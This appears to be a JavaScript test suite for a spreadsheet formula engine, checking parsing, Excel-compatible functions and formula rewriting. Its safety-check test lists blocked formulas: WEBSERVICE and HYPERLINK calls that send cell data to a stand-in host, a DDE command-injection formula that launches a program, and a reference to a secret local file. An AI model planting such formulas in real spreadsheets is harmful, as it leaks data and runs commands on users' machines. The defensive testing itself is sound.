// 수식 엔진(desktop/xlsx/formula): 파서, 계산기, 함수, 수식 글 고치기, 안전 검사
import test from "node:test";
import assert from "node:assert/strict";
import {
  FormulaError,
  SUPPORTED_FUNCTIONS,
  checkFormulaSafety,
  colToName,
  evaluateFormula,
  functionNames,
  nameToCol,
  parseA1,
  parseFormula,
  parseRangeA1,
  parseSheetRef,
  quoteSheetName,
  rangeToA1,
  removeSheetFromFormula,
  renameSheetInFormula,
  shiftFormula,
  toA1,
  tokenize,
  translateFormula,
  unsupportedParts,
} from "../desktop/xlsx/formula/index.js";
import { dateToSerial } from "../desktop/xlsx/dates.js";

/**
 * 시험용 통합 문서: { 시트: { A1: 값 또는 "=수식" } }. 수식 칸은 읽을 때 재귀로 계산한다 (순환은 #REF!로).
 */
const book = (sheets, { names = {}, now = new Date(2026, 9, 9, 14, 30) } = {}) => {
  const data = new Map();
  for (const [sheet, cells] of Object.entries(sheets)) {
    const map = new Map();
    for (const [address, value] of Object.entries(cells)) {
      const { row, col } = parseA1(address);
      map.set(`${row},${col}`, value);
    }
    data.set(sheet, map);
  }
  const computing = new Set();
  const resolveSheet = (name) => [...data.keys()].find((sheet) => sheet.toLowerCase() === String(name).toLowerCase()) ?? null;
  const ctxFor = (sheet, row, col) => ({
    sheet,
    row,
    col,
    date1904: false,
    now: () => now,
    random: () => 0.5,
    resolveSheet,
    usedRange: (name) => {
      const keys = [...(data.get(name)?.keys() || [])].map((key) => key.split(",").map(Number));
      if (!keys.length) return null;
      return { top: 0, left: 0, bottom: Math.max(...keys.map(([r]) => r)), right: Math.max(...keys.map(([, c]) => c)) };
    },
    name: (name) => (names[name] ? parseFormula(names[name]) : null),
    formula: (name, r, c) => {
      const value = data.get(name)?.get(`${r},${c}`);
      return typeof value === "string" && value.startsWith("=") ? value : null;
    },
    cell: (name, r, c) => {
      const value = data.get(name)?.get(`${r},${c}`);
      if (value === undefined) return null;
      if (typeof value === "string" && value.startsWith("=")) {
        const key = `${name}!${r},${c}`;
        if (computing.has(key)) return new FormulaError("#REF!");
        computing.add(key);
        try {
          return evaluateFormula(parseFormula(value.slice(1)), ctxFor(name, r, c));
        } finally {
          computing.delete(key);
        }
      }
      return value;
    },
  });
  /** 수식 하나 계산 (기본: Sheet1의 Z100 자리에서) */
  return (formula, at = "Z100", sheet = Object.keys(sheets)[0] || "Sheet1") => {
    const { row, col } = parseA1(at);
    return evaluateFormula(parseFormula(formula), ctxFor(sheet, row, col));
  };
};

const code = (value) => (value instanceof FormulaError ? value.code : value);
const near = (actual, expected, digits = 9) => assert.ok(Math.abs(actual - expected) < 10 ** -digits, `${actual} ≈ ${expected}`);

test("주소 도우미", () => {
  assert.equal(colToName(0), "A");
  assert.equal(colToName(25), "Z");
  assert.equal(colToName(26), "AA");
  assert.equal(colToName(16383), "XFD");
  assert.equal(nameToCol("AA"), 26);
  assert.deepEqual(parseA1("$B$3"), { row: 2, col: 1, rowAbs: true, colAbs: true });
  assert.equal(parseA1("XFE1"), null);
  assert.equal(toA1(2, 1, { colAbs: true }), "$B3");
  assert.deepEqual(parseRangeA1("B5:A1"), { top: 0, left: 0, bottom: 4, right: 1 });
  assert.deepEqual(parseRangeA1("A:C"), { top: 0, left: 0, bottom: 1048575, right: 2 });
  assert.deepEqual(parseRangeA1("2:4"), { top: 1, left: 0, bottom: 3, right: 16383 });
  assert.equal(rangeToA1({ top: 4, left: 1, bottom: 4, right: 1 }), "B5");
  assert.equal(rangeToA1({ top: 0, left: 0, bottom: 1048575, right: 2 }), "A:C");
  assert.equal(quoteSheetName("Sheet1"), "Sheet1");
  assert.equal(quoteSheetName("매출"), "매출");
  assert.equal(quoteSheetName("My Sheet"), "'My Sheet'");
  assert.equal(quoteSheetName("Bob's"), "'Bob''s'");
  assert.equal(quoteSheetName("A1"), "'A1'");
  assert.equal(quoteSheetName("2024"), "'2024'");
  assert.deepEqual(parseSheetRef("'My Sheet'!A1:B2"), { sheet: "My Sheet", range: { top: 0, left: 0, bottom: 1, right: 1 } });
  assert.deepEqual(parseSheetRef("B2"), { sheet: null, range: { top: 1, left: 1, bottom: 1, right: 1 } });
});

test("파서: 토큰 위치, 시트 이름, 함수 이름, 배열 상수, 외부 참조", () => {
  const tokens = tokenize("SUM( A1 , 'My Sheet'!B2:C3 )");
  assert.deepEqual(
    tokens.map((token) => token.type),
    ["func", "paren", "space", "ref", "space", "comma", "space", "ref", "space", "paren"]
  );
  assert.equal(tokens[7].sheet, "My Sheet");
  assert.equal(tokens[7].text, "'My Sheet'!B2:C3");
  const ast = parseFormula("=_xlfn.XLOOKUP(1, A:A, 'Bob''s'!1:3) + STDEV.S({1,2;3,4})");
  assert.deepEqual([...functionNames(ast)], ["XLOOKUP", "STDEV.S"]);
  assert.equal(ast.left.args[2].sheet, "Bob's");
  assert.equal(ast.left.args[2].whole, "row");
  assert.deepEqual(ast.right.args[0].rows.map((row) => row.map((item) => item.value)), [[1, 2], [3, 4]]);
  assert.equal(parseFormula("IF(A1,,1)").args[1].type, "missing");
  assert.equal(parseFormula("[1]Sheet1!A1").type, "external");
  assert.equal(parseFormula("Table1[Col]").type, "structured");
  assert.deepEqual(unsupportedParts(parseFormula("FOO(1)+Table1[A]")), ["함수 FOO", "표 참조"]);
  assert.throws(() => parseFormula("SUM(1"), /닫히지/);
  assert.throws(() => parseFormula("1 +"), /끝나지/);
  assert.equal(parseFormula("LOG10(100)").type, "func");
});

test("연산자 우선순위와 형 변환 (엑셀과 같게)", () => {
  const calc = book({ Sheet1: { A1: 3, A2: "4", A3: "글", A4: true } });
  assert.equal(calc("-2^2"), 4);
  assert.equal(calc("2^3^2"), 64);
  assert.equal(calc("1+2*3"), 7);
  assert.equal(calc("(1+2)*3"), 9);
  assert.equal(calc("50%*2"), 1);
  assert.equal(calc("2^3%"), 2 ** 0.03);
  assert.equal(calc('"a"&"b"&1.5'), "ab1.5");
  assert.equal(calc('1&""'), "1");
  assert.equal(calc('1/3&""'), "0.333333333333333");
  assert.equal(calc("1+1=2"), true);
  assert.equal(calc('"abc"="ABC"'), true);
  assert.equal(calc('1<"a"'), true);
  assert.equal(calc('"z"<TRUE'), true);
  assert.equal(calc("0.1+0.2=0.3"), true);
  assert.equal(calc("A1+A2"), 7, "글자 숫자는 숫자로");
  assert.equal(code(calc("A1+A3")), "#VALUE!");
  assert.equal(calc("A4+1"), 2);
  assert.equal(calc("B9"), 0, "빈 칸 참조는 0");
  assert.equal(calc('B9&"x"'), "x");
  assert.equal(code(calc("1/0")), "#DIV/0!");
  assert.equal(code(calc("A1/(A1-3)")), "#DIV/0!");
  assert.equal(code(calc("NOSUCH(1)")), "#NAME?");
  assert.equal(code(calc("없는이름+1")), "#NAME?");
  assert.equal(calc('"1,000"+1'), 1001);
});

test("집계: SUM·AVERAGE·COUNT 계열, 범위 안 글자는 건너뛴다", () => {
  const calc = book({ Sheet1: { A1: 10, A2: 20, A3: "글", A4: true, A5: 30, B1: "사과", B2: "배", B3: "사과", B4: "Apple", B5: "" } });
  assert.equal(calc("SUM(A1:A5)"), 60);
  assert.equal(calc('SUM(A1:A5, "5", TRUE)'), 66);
  assert.equal(code(calc('SUM(1, "x")')), "#VALUE!");
  assert.equal(calc("AVERAGE(A1:A5)"), 20);
  assert.equal(calc("AVERAGEA(A1:A5)"), 61 / 5);
  assert.equal(code(calc("AVERAGE(C1:C3)")), "#DIV/0!");
  assert.equal(calc("COUNT(A1:A5)"), 3);
  assert.equal(calc("COUNTA(A1:B5)"), 10);
  assert.equal(calc("COUNTBLANK(B1:B6)"), 2);
  assert.equal(calc("MAX(A:A)"), 30);
  assert.equal(calc("MIN(A1:A5)"), 10);
  assert.equal(calc("MEDIAN(1,5,2,8)"), 3.5);
  assert.equal(calc("MODE(1,2,2,3,3)"), 2);
  assert.equal(calc("LARGE(A1:A5,2)"), 20);
  assert.equal(calc("SMALL(A1:A5,1)"), 10);
  assert.equal(calc("RANK(20,A1:A5)"), 2);
  assert.equal(calc("RANK(20,A1:A5,1)"), 2);
  near(calc("STDEV.S(2,4,4,4,5,5,7,9)"), 2.138089935299395);
  assert.equal(calc("STDEV.P(2,4,4,4,5,5,7,9)"), 2);
  assert.equal(calc("PRODUCT(2,3,4)"), 24);
  assert.equal(calc("SUBTOTAL(9,A1:A5)"), 60);
  assert.equal(calc("SUBTOTAL(101,A1:A5)"), 20);
});

test("조건 집계: COUNTIF(S)·SUMIF(S)·AVERAGEIF·MAXIFS 기준", () => {
  const calc = book({
    Sheet1: {
      A1: "사과", A2: "배", A3: "사과", A4: "포도", A5: "사과주스", A6: null,
      B1: 100, B2: 200, B3: 300, B4: 400, B5: 50, B6: 7,
      C1: "서울", C2: "부산", C3: "부산", C4: "서울", C5: "서울", C6: "서울",
    },
  });
  assert.equal(calc('COUNTIF(A1:A6,"사과")'), 2);
  assert.equal(calc('COUNTIF(A1:A6,"사과*")'), 3);
  assert.equal(calc('COUNTIF(A1:A6,"?")'), 1);
  assert.equal(calc('COUNTIF(A1:A6,"<>사과")'), 4);
  assert.equal(calc('COUNTIF(B1:B6,">=200")'), 3);
  assert.equal(calc("COUNTIF(B1:B6,300)"), 1);
  assert.equal(calc('COUNTIF(B1:B6,"300")'), 1);
  assert.equal(calc('COUNTIF(A1:A6,"")'), 1);
  assert.equal(calc('SUMIF(A1:A6,"사과",B1:B6)'), 400);
  assert.equal(calc('SUMIF(B1:B6,">100")'), 900);
  assert.equal(calc('SUMIFS(B1:B6,A1:A6,"사과*",C1:C6,"서울")'), 150);
  assert.equal(calc('COUNTIFS(A1:A6,"사과*",C1:C6,"부산")'), 1);
  assert.equal(calc('AVERAGEIF(C1:C6,"서울",B1:B6)'), (100 + 400 + 50 + 7) / 4);
  assert.equal(calc('MAXIFS(B1:B6,C1:C6,"부산")'), 300);
  assert.equal(calc('MINIFS(B1:B6,C1:C6,"서울")'), 7);
  assert.equal(code(calc('SUMIFS(B1:B6,A1:A5,"사과")')), "#VALUE!");
  assert.equal(calc('COUNTIF(A1:A6,"~*")'), 0);
});

test("찾기: VLOOKUP 정확·근사, INDEX/MATCH, XLOOKUP, HLOOKUP, LOOKUP", () => {
  const calc = book({
    Sheet1: {
      A1: "코드", B1: "이름", C1: "가격",
      A2: "A01", B2: "연필", C2: 500,
      A3: "B02", B3: "지우개", C3: 300,
      A4: "C03", B4: "공책", C4: 1200,
      E1: 0, F1: "F", E2: 60, F2: "D", E3: 70, F3: "C", E4: 80, F4: "B", E5: 90, F5: "A",
    },
  });
  assert.equal(calc('VLOOKUP("B02",A2:C4,2,FALSE)'), "지우개");
  assert.equal(calc('VLOOKUP("b02",A2:C4,3,0)'), 300);
  assert.equal(code(calc('VLOOKUP("Z99",A2:C4,2,FALSE)')), "#N/A");
  assert.equal(code(calc('VLOOKUP("A01",A2:C4,4,FALSE)')), "#REF!");
  assert.equal(calc("VLOOKUP(85,E1:F5,2)"), "B");
  assert.equal(calc("VLOOKUP(90,E1:F5,2,TRUE)"), "A");
  assert.equal(code(calc("VLOOKUP(-1,E1:F5,2)")), "#N/A");
  assert.equal(calc('VLOOKUP("C*",A2:C4,2,FALSE)'), "공책");
  assert.equal(calc('MATCH("공책",B1:B4,0)'), 4);
  assert.equal(calc("MATCH(75,E1:E5)"), 3);
  assert.equal(calc('INDEX(B1:B4,MATCH("C03",A1:A4,0))'), "공책");
  assert.equal(calc("INDEX(A1:C4,3,3)"), 300);
  assert.equal(calc("SUM(INDEX(A1:C4,0,3))"), 2000);
  assert.equal(calc('XLOOKUP("A01",A2:A4,C2:C4)'), 500);
  assert.equal(calc('XLOOKUP("없음",A2:A4,C2:C4,"없어요")'), "없어요");
  assert.equal(code(calc('XLOOKUP("없음",A2:A4,C2:C4)')), "#N/A");
  assert.equal(calc("XLOOKUP(65,E1:E5,F1:F5,,-1)"), "D");
  assert.equal(calc("XLOOKUP(65,E1:E5,F1:F5,,1)"), "C");
  assert.equal(calc('XMATCH("C03",A1:A4)'), 4);
  assert.equal(calc('HLOOKUP("가격",A1:C4,2,FALSE)'), 500);
  assert.equal(calc("LOOKUP(72,E1:E5,F1:F5)"), "C");
  assert.equal(calc("ROWS(A1:C4)*10+COLUMNS(A1:C4)"), 43);
  assert.equal(calc("ROW(B7)+COLUMN(C1)"), 10);
  assert.equal(calc("ROW()", "D5"), 5);
  assert.equal(calc('ADDRESS(3,2)&ADDRESS(3,2,4)&ADDRESS(1,1,1,TRUE,"My Sheet")'), "$B$3B3'My Sheet'!$A$1");
  assert.equal(calc("SUM(A2:INDEX(C2:C4,2))"), 800, "A2:INDEX(…) 범위");
});

test("논리: IF·IFS·IFERROR·IFNA·AND·OR·SWITCH·CHOOSE", () => {
  const calc = book({ Sheet1: { A1: 5, A2: 0 } });
  assert.equal(calc('IF(A1>3,"크다","작다")'), "크다");
  assert.equal(calc("IF(A2,1)"), false);
  assert.equal(calc("IF(A1,,1)"), 0);
  assert.equal(calc('IFS(A1>10,"a",A1>3,"b",TRUE,"c")'), "b");
  assert.equal(code(calc("IFS(A1>10,1)")), "#N/A");
  assert.equal(calc('IFERROR(1/A2,"없음")'), "없음");
  assert.equal(calc("IFERROR(1/A1,0)"), 0.2);
  assert.equal(calc('IFNA(VLOOKUP(9,A1:A2,1,0),"없음")'), "없음");
  assert.equal(code(calc('IFNA(1/0,"x")')), "#DIV/0!");
  assert.equal(calc("AND(A1>1,A1<10)"), true);
  assert.equal(calc("OR(A2,FALSE)"), false);
  assert.equal(calc("XOR(TRUE,TRUE,TRUE)"), true);
  assert.equal(calc("NOT(A2)"), true);
  assert.equal(calc('SWITCH(A1,1,"하나",5,"다섯","기타")'), "다섯");
  assert.equal(calc('SWITCH(9,1,"하나","기타")'), "기타");
  assert.equal(calc('CHOOSE(2,"가","나","다")'), "나");
  assert.equal(code(calc('CHOOSE(4,"가","나","다")')), "#VALUE!");
  assert.equal(calc("IF(TRUE,1,1/0)"), 1, "고르지 않은 쪽은 계산하지 않는다");
});

test("글자 함수와 TEXT", () => {
  const calc = book({ Sheet1: { A1: "  Hello   World  ", A2: "가나다라마", A3: 1234567.891 } });
  assert.equal(calc("TRIM(A1)"), "Hello World");
  assert.equal(calc("LEN(A2)"), 5);
  assert.equal(calc("LEFT(A2,2)&RIGHT(A2)&MID(A2,2,3)"), "가나마나다라");
  assert.equal(calc('UPPER("abc")&LOWER("ABC")&PROPER("hello wORLD")'), "ABCabcHello World");
  assert.equal(calc('CONCATENATE("a",1,TRUE)'), "a1TRUE");
  assert.equal(calc('TEXTJOIN(",",TRUE,"a","",A2)'), "a,가나다라마");
  assert.equal(calc('FIND("o",TRIM(A1))'), 5);
  assert.equal(code(calc('FIND("O",TRIM(A1))')), "#VALUE!");
  assert.equal(calc('SEARCH("W*d",TRIM(A1))'), 7);
  assert.equal(calc('SUBSTITUTE("a-b-c","-","+")'), "a+b+c");
  assert.equal(calc('SUBSTITUTE("a-b-c","-","+",2)'), "a-b+c");
  assert.equal(calc('REPLACE("abcdef",2,3,"X")'), "aXef");
  assert.equal(calc('REPT("ab",3)'), "ababab");
  assert.equal(calc('EXACT("a","A")'), false);
  assert.equal(calc("CHAR(65)&CODE(\"A\")&UNICHAR(44032)&UNICODE(\"가\")"), "A65가44032");
  assert.equal(calc('VALUE("1,234.5")'), 1234.5);
  assert.equal(calc('VALUE("50%")'), 0.5);
  assert.equal(calc('NUMBERVALUE("1.234,5",",",".")'), 1234.5);
  assert.equal(calc("FIXED(A3,1)"), "1,234,567.9");
  assert.equal(calc("FIXED(A3,-2,TRUE)"), "1234600");
  assert.equal(calc('TEXT(A3,"#,##0")'), "1,234,568");
  assert.equal(calc('TEXT(0.256,"0.0%")'), "25.6%");
  assert.equal(calc('TEXT(DATE(2026,10,9),"yyyy-mm-dd")'), "2026-10-09");
  assert.equal(calc('TEXT("2026-10-09","yyyy년 m월 d일")'), "2026년 10월 9일");
  assert.equal(calc('T("a")&T(1)&N(TRUE)&N("x")'), "a10");
});

test("날짜: DATE·EOMONTH·DATEDIF·NETWORKDAYS, 1900-02-29", () => {
  const calc = book({ Sheet1: { A1: dateToSerial(2026, 1, 31), A2: dateToSerial(2026, 10, 9) } });
  assert.equal(calc("DATE(2026,10,9)"), 46304);
  assert.equal(calc("DATE(1900,2,29)"), 60, "엑셀의 없는 날 1900-02-29");
  assert.equal(calc("DATE(1900,3,1)"), 61);
  assert.equal(calc("DATE(2026,13,1)"), calc("DATE(2027,1,1)"));
  assert.equal(calc("DATE(2026,3,0)"), calc("DATE(2026,2,28)"));
  assert.equal(calc("YEAR(A2)*10000+MONTH(A2)*100+DAY(A2)"), 20261009);
  assert.equal(calc("MONTH(60)*100+DAY(60)"), 229);
  assert.equal(calc("EOMONTH(A1,1)"), dateToSerial(2026, 2, 28));
  assert.equal(calc("EOMONTH(A1,-1)"), dateToSerial(2025, 12, 31));
  assert.equal(calc("EDATE(A1,1)"), dateToSerial(2026, 2, 28));
  assert.equal(calc("DATEDIF(DATE(2000,5,20),A2,\"Y\")"), 26);
  assert.equal(calc('DATEDIF(DATE(2026,1,15),A2,"M")'), 8);
  assert.equal(calc('DATEDIF(DATE(2026,1,15),A2,"MD")'), 24);
  assert.equal(calc('DATEDIF(DATE(2026,1,15),A2,"D")'), dateToSerial(2026, 10, 9) - dateToSerial(2026, 1, 15));
  assert.equal(code(calc('DATEDIF(A2,A1,"D")')), "#NUM!");
  assert.equal(calc("NETWORKDAYS(DATE(2026,10,1),DATE(2026,10,31))"), 22);
  assert.equal(calc("NETWORKDAYS(DATE(2026,10,1),DATE(2026,10,31),{46302,46304})"), 20);
  assert.equal(calc("WORKDAY(DATE(2026,10,9),1)"), dateToSerial(2026, 10, 12));
  assert.equal(calc("WEEKDAY(A2)"), 6, "2026-10-09는 금요일");
  assert.equal(calc("WEEKDAY(A2,2)"), 5);
  assert.equal(calc("WEEKNUM(DATE(2026,1,1))"), 1);
  assert.equal(calc("WEEKNUM(DATE(2026,1,4))"), 2);
  assert.equal(calc("WEEKNUM(DATE(2026,1,1),21)"), 1);
  assert.equal(calc("DAYS(A2,A1)"), dateToSerial(2026, 10, 9) - dateToSerial(2026, 1, 31));
  assert.equal(calc("TODAY()"), 46304);
  near(calc("NOW()"), 46304 + 14.5 / 24, 6);
  assert.equal(calc("HOUR(NOW())*100+MINUTE(NOW())"), 1430);
  near(calc("TIME(12,30,0)"), 12.5 / 24);
  assert.equal(calc('DATEVALUE("2026-10-09")'), 46304);
  near(calc('TIMEVALUE("18:00")'), 0.75);
  assert.equal(calc("YEARFRAC(DATE(2026,1,1),DATE(2026,7,1))"), 0.5);
});

test("수학·재무", () => {
  const calc = book({ Sheet1: {} });
  assert.equal(calc("ROUND(2.5,0)"), 3);
  assert.equal(calc("ROUND(-2.5,0)"), -3);
  assert.equal(calc("ROUND(1.005,2)"), 1.01);
  assert.equal(calc("ROUND(1234.5,-2)"), 1200);
  assert.equal(calc("ROUNDUP(1.1*100,0)"), 110, "부동소수 잡음에 올림하지 않는다");
  assert.equal(calc("ROUNDDOWN(-3.79,1)"), -3.7);
  assert.equal(calc("INT(-3.5)"), -4);
  assert.equal(calc("TRUNC(-3.5)"), -3);
  assert.equal(calc("MOD(-3,2)"), 1);
  assert.equal(code(calc("MOD(3,0)")), "#DIV/0!");
  assert.equal(calc("CEILING(2.5,1)"), 3);
  assert.equal(calc("FLOOR(-2.5,-2)"), -2);
  assert.equal(calc("MROUND(10,3)"), 9);
  assert.equal(calc("EVEN(3)+ODD(2)"), 7);
  assert.equal(calc("GCD(12,18)+LCM(4,6)"), 18);
  assert.equal(calc("FACT(5)"), 120);
  assert.equal(code(calc("SQRT(-1)")), "#NUM!");
  assert.equal(calc("POWER(2,10)"), 1024);
  assert.equal(calc("ABS(-3)+SIGN(-2)"), 2);
  near(calc("PMT(0.05/12,36,-10000000)"), 299708.971046656, 6);
  near(calc("FV(0.06/12,10,-200,-500,1)"), 2581.40337406, 6);
  near(calc("PV(0.08/12,240,500)"), -59777.14585118, 6);
  near(calc("NPER(0.01,-100,1000)"), 10.5886444594, 8);
  near(calc("RATE(48,-200,8000)"), 0.007701472, 8);
  near(calc("NPV(0.1,-10000,3000,4200,6800)"), 1188.443412, 5);
  near(calc("IPMT(0.1/12,1,36,8000)"), -66.66666667, 6);
  near(calc("PPMT(0.1/12,1,24,2000)"), -75.62318601, 6);
  assert.equal(calc("RANDBETWEEN(1,10)"), 6);
  assert.equal(calc("PI()"), Math.PI);
});

test("배열: SUMPRODUCT, 원소별 연산, 암묵적 교차", () => {
  const calc = book({ Sheet1: { A1: 1, A2: 2, A3: 3, B1: 10, B2: 20, B3: 30, C1: "x", C2: "y", C3: "x" } });
  assert.equal(calc("SUMPRODUCT(A1:A3,B1:B3)"), 140);
  assert.equal(calc("SUMPRODUCT((A1:A3>1)*(B1:B3))"), 50);
  assert.equal(calc('SUMPRODUCT((C1:C3="x")*A1:A3)'), 4);
  assert.equal(calc("SUMPRODUCT(--(A1:A3>=2))"), 2);
  assert.equal(code(calc("SUMPRODUCT(A1:A3,B1:B2)")), "#VALUE!");
  assert.equal(calc("SUM(IF(A1:A3>1,B1:B3,0))"), 50);
  assert.equal(calc("SUM({1,2;3,4}*2)"), 20);
  assert.equal(calc("A1:A3*2", "D2"), 4, "같은 행과 겹치는 칸 (암묵적 교차)");
  assert.equal(code(calc("A1:A3", "D9")), "#VALUE!");
  assert.equal(calc("SUM(ISNUMBER(A1:C3)*1)"), 6);
  assert.equal(calc("A1:B2 B2:B3"), 20, "교차 연산자");
  assert.equal(code(calc("A1:A2 B1:B2")), "#NULL!");
});

test("시트 이름·정의된 이름·연쇄 계산", () => {
  const calc = book(
    {
      Sheet1: { A1: "=A2*2", A2: "=A3+1", A3: 4, B1: "='My Sheet'!A1+매출!B2", C1: "=C1+1" },
      "My Sheet": { A1: 100 },
      매출: { B2: 7 },
    },
    { names: { 세율: "0.1", 기준: "Sheet1!$A$3" } }
  );
  assert.equal(calc("A1"), 10);
  assert.equal(calc("B1"), 107);
  assert.equal(calc("'my sheet'!A1"), 100, "시트 이름은 대소문자 무시");
  assert.equal(code(calc("없는시트!A1")), "#REF!");
  assert.equal(calc("1000*세율"), 100);
  assert.equal(calc("기준*2"), 8);
  assert.equal(code(calc("C1")), "#REF!", "순환은 모델이 오류로");
  assert.equal(calc("SUM(매출!B:B)"), 7);
});

test("수식 글 고치기: translateFormula (복사·채우기)", () => {
  assert.equal(translateFormula("=A1+$B$2+C$3+$D4", 1, 1), "=B2+$B$2+D$3+$D5");
  assert.equal(translateFormula("SUM( A1:B2 ,Sheet2!C:C, 1:1)", 2, 0), "SUM( A3:B4 ,Sheet2!C:C, 3:3)");
  assert.equal(translateFormula("A1*2", -1, 0), "#REF!*2");
  assert.equal(translateFormula("'My Sheet'!A1", -1, 0), "'My Sheet'!#REF!");
  assert.equal(translateFormula('IF(A1>0, "A1", sum(A1))', 0, 1), 'IF(B1>0, "A1", sum(B1))', "글자와 함수 이름 표기는 그대로");
  assert.equal(translateFormula("XFD1+1", 0, 1), "#REF!+1");
});

test("수식 글 고치기: shiftFormula (행·열 넣고 지우기)", () => {
  const rows = (text, at, count, sheet = "Sheet1") => shiftFormula(text, { formulaSheet: "Sheet1", sheet, axis: "row", at, count });
  const cols = (text, at, count) => shiftFormula(text, { formulaSheet: "Sheet1", sheet: "Sheet1", axis: "col", at, count });
  assert.equal(rows("=A1+A5+$A$6", 2, 2), "=A1+A7+$A$8", "행 넣기: 아래는 내려가고 절대 참조도 옮긴다");
  assert.equal(rows("SUM(A1:A5)", 2, 1), "SUM(A1:A6)", "걸친 범위는 늘어난다");
  assert.equal(rows("SUM(A3:A5)", 2, 1), "SUM(A4:A6)");
  assert.equal(rows("SUM(A1:A5)", 5, 1), "SUM(A1:A5)", "범위 바로 아래에 넣으면 그대로");
  assert.equal(rows("SUM(A:A)+A3", 0, 1), "SUM(A:A)+A4", "전체 열 참조는 그대로");
  assert.equal(rows("=A1+A3+A6", 2, -2), "=A1+#REF!+A4", "지운 칸은 #REF!");
  assert.equal(rows("SUM(A2:A6)", 2, -2), "SUM(A2:A4)", "걸친 범위는 줄어든다");
  assert.equal(rows("SUM(A3:A4)", 2, -2), "SUM(#REF!)", "통째로 지운 범위는 #REF!");
  assert.equal(rows("SUM(A2:A3)", 2, -2), "SUM(A2:A2)");
  assert.equal(rows("Sheet2!A5+A5", 0, 1, "Sheet2"), "Sheet2!A6+A5", "다른 시트 참조만");
  assert.equal(rows("sheet2!A5", 0, 1, "Sheet2"), "sheet2!A6", "시트 이름은 대소문자 무시");
  assert.equal(rows("SUM(2:4)", 0, 1), "SUM(3:5)");
  assert.equal(cols("=B1+$D$1+SUM(A1:C1)", 1, 1), "=C1+$E$1+SUM(A1:D1)");
  assert.equal(cols("=B1+C1", 1, -1), "=#REF!+B1");
  assert.equal(cols("SUM(1:1)", 0, 3), "SUM(1:1)", "열 넣기에서 전체 행 참조는 그대로");
});

test("수식 글 고치기: 시트 이름 바꾸기·지우기", () => {
  assert.equal(renameSheetInFormula("Sheet1!A1+'Sheet1'!B2+Other!A1+A1", "Sheet1", "매출 2026"), "'매출 2026'!A1+'매출 2026'!B2+Other!A1+A1");
  assert.equal(renameSheetInFormula("SUM(old!A:A)", "OLD", "New"), "SUM(New!A:A)");
  assert.equal(removeSheetFromFormula("Gone!A1+Keep!A1", "gone"), "#REF!+Keep!A1");
});

test("안전 검사: 바깥과 통하는 수식은 막고 보통 수식은 통과", () => {
  assert.deepEqual(checkFormulaSafety("=SUM(A1:A3)*2"), { ok: true, reasons: [] });
  assert.equal(checkFormulaSafety('=VLOOKUP("a",Sheet2!A:B,2,0)').ok, true);
  assert.equal(checkFormulaSafety('="HYPERLINK"&A1').ok, true, "글자 안의 이름은 괜찮다");
  for (const formula of [
    '=WEBSERVICE("http://x.example/?"&A1)',
    '=HYPERLINK("http://x.example/?"&A1,"클릭")',
    '=_xlfn.IMPORTXML("http://x","//a")',
    '=IMPORTDATA("http://x")',
    "=[1]Sheet1!A1",
    "='C:\\secret\\[book.xlsx]Sheet1'!A1",
    "=cmd|' /C calc'!A0",
    "=RTD(\"a\",,\"b\")",
  ]) {
    const result = checkFormulaSafety(formula);
    assert.equal(result.ok, false, formula);
    assert.ok(result.reasons.length > 0);
  }
  assert.equal(checkFormulaSafety(`=${"1+".repeat(5000)}1`).ok, false);
  assert.equal(checkFormulaSafety("=SUM(").ok, false);
});

test("지원 함수 목록", () => {
  assert.ok(SUPPORTED_FUNCTIONS.size >= 110, `${SUPPORTED_FUNCTIONS.size}개`);
  for (const name of ["SUMIFS", "XLOOKUP", "TEXTJOIN", "NETWORKDAYS", "PMT", "STDEV.S", "IFS", "SUBTOTAL"]) assert.ok(SUPPORTED_FUNCTIONS.has(name), name);
});
